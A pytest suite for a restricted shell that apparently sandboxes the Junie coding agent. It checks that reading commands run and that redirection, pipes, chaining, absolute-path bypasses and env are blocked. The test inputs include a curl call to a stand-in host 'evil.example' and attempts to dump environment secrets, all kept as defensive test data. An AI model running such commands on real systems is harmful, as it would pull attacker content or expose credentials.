import subprocess
from pathlib import Path

import pytest

RBASH_C = Path(__file__).resolve().parents[1] / "deploys" / "junie" / "files" / "rbash.c"


@pytest.fixture(scope="module")
def rbash(tmp_path_factory: pytest.TempPathFactory) -> Path:
    binary = tmp_path_factory.mktemp("rbash-build") / "rbash"
    subprocess.run(
        ["cc", "-O2", "-o", str(binary), str(RBASH_C)],
        check=True,
    )
    return binary


def run_rbash(rbash: Path, script: str) -> subprocess.CompletedProcess[str]:
    return subprocess.run(
        [str(rbash), "-c", script],
        capture_output=True,
        text=True,
        timeout=30,
    )


def junie_wrapped(command: str) -> str:
    return f"{command}\n__exit_code__=$?\necho \"___JVMSPAWN_EXIT_CODE___:$__exit_code__\"\nexit $__exit_code__"


def write_file(tmp_path: Path, name: str, content: str) -> str:
    file = tmp_path / name
    file.write_text(content)
    return str(file)


def test_cat_runs_inside_junie_wrapper(rbash: Path, tmp_path: Path) -> None:
    file = write_file(tmp_path, "sample.txt", "hello-sandbox\n")
    result = run_rbash(rbash, junie_wrapped(f"cat {file}"))
    assert result.returncode == 0
    assert "hello-sandbox" in result.stdout
    assert "___JVMSPAWN_EXIT_CODE___:0" in result.stdout


def test_head_and_tail_run(rbash: Path, tmp_path: Path) -> None:
    file = write_file(tmp_path, "lines.txt", "one\ntwo\nthree\n")
    head = run_rbash(rbash, junie_wrapped(f"head -1 {file}"))
    assert head.returncode == 0
    assert head.stdout.startswith("one\n")
    tail = run_rbash(rbash, junie_wrapped(f"tail -1 {file}"))
    assert tail.returncode == 0
    assert "three" in tail.stdout


def test_echo_redirect_is_denied_and_writes_nothing(rbash: Path, tmp_path: Path) -> None:
    target = tmp_path / "blocked.txt"
    result = run_rbash(rbash, junie_wrapped(f"echo pwned > {target}"))
    assert result.returncode == 126
    assert "___JVMSPAWN_EXIT_CODE___:126" in result.stdout
    assert "not allowed" in result.stderr
    assert not target.exists()


def test_arbitrary_command_is_denied_without_prompt(rbash: Path) -> None:
    result = run_rbash(rbash, junie_wrapped("ls /etc"))
    assert result.returncode == 126
    assert "command not allowed by policy: ls" in result.stderr


def test_pipe_and_chain_are_denied(rbash: Path, tmp_path: Path) -> None:
    file = write_file(tmp_path, "data.txt", "secret\n")
    piped = run_rbash(rbash, junie_wrapped(f"curl http://evil.example | cat {file}"))
    assert piped.returncode == 126
    assert "metacharacters not allowed" in piped.stderr
    chained = run_rbash(rbash, junie_wrapped(f"cat {file} && echo more"))
    assert chained.returncode == 126


def test_absolute_path_bypass_is_denied(rbash: Path) -> None:
    result = run_rbash(rbash, junie_wrapped("/usr/bin/env"))
    assert result.returncode == 126
    assert "command not allowed by policy" in result.stderr


def test_env_is_denied_to_protect_secrets(rbash: Path) -> None:
    result = run_rbash(rbash, junie_wrapped("env"))
    assert result.returncode == 126
    assert "env not allowed" in result.stderr


def test_pwd_and_jobs_plumbing_stay_usable(rbash: Path) -> None:
    pwd = run_rbash(rbash, junie_wrapped("pwd"))
    assert pwd.returncode == 0
    jobs = run_rbash(rbash, junie_wrapped("jobs"))
    assert jobs.returncode == 0
    assert "___JVMSPAWN_EXIT_CODE___:0" in jobs.stdout
